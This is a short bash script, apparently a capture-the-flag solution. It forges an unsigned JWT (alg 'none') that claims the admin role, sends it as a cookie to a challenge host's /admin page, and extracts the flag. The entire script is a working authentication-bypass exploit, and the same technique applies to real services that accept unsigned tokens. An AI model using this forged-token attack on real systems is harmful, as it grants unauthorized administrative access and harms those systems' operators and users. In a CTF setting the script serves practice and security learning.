#!/bin/bash
b64url() { python3 -c "import base64,sys; print(base64.urlsafe_b64encode(sys.argv[1].encode()).rstrip(b'=').decode())" "$1"; }
H=$(b64url '{"alg":"none","typ":"JWT"}')
P=$(b64url '{"username":"guest","role":"admin"}')
TOKEN="$H.$P."
curl -s https://lt560zwl9uv6.boroctf.com/admin -H "Cookie: token=$TOKEN" | grep -oE 'boroCTF\{[^}]*\}'
